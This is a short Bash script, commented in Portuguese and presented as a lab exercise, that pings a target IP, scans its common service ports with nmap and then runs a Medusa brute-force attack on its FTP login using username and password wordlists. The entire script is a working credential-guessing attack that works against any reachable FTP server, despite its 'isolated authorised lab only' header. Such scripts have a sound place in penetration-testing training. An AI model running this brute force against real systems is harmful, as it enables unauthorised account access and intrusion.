#!/bin/bash
#
# lab_recon_ftp.sh
# Script de laboratório: reconhecimento + força bruta FTP com Medusa.
# USO EXCLUSIVO EM AMBIENTE DE LABORATÓRIO ISOLADO E AUTORIZADO.
#
# Uso: ./lab_recon_ftp.sh <IP_ALVO>

set -euo pipefail

ALVO="${1:-}"
WORDLIST_DIR="$(dirname "$0")/../wordlists"

if [ -z "$ALVO" ]; then
  echo "Uso: $0 <IP_ALVO>"
  exit 1
fi

echo "[*] Verificando conectividade com $ALVO..."
ping -c 2 "$ALVO" || { echo "[!] Alvo inacessível. Verifique a rede host-only."; exit 1; }

echo "[*] Executando reconhecimento de portas/serviços (Nmap)..."
nmap -sV -p 21,22,80,139,445 "$ALVO"

echo "[*] Iniciando força bruta em FTP com Medusa..."
medusa -h "$ALVO" \
  -U "$WORDLIST_DIR/usuarios.txt" \
  -P "$WORDLIST_DIR/senhas.txt" \
  -M ftp -t 4

echo "[*] Finalizado. Revise a saída acima em busca de 'ACCOUNT FOUND'."
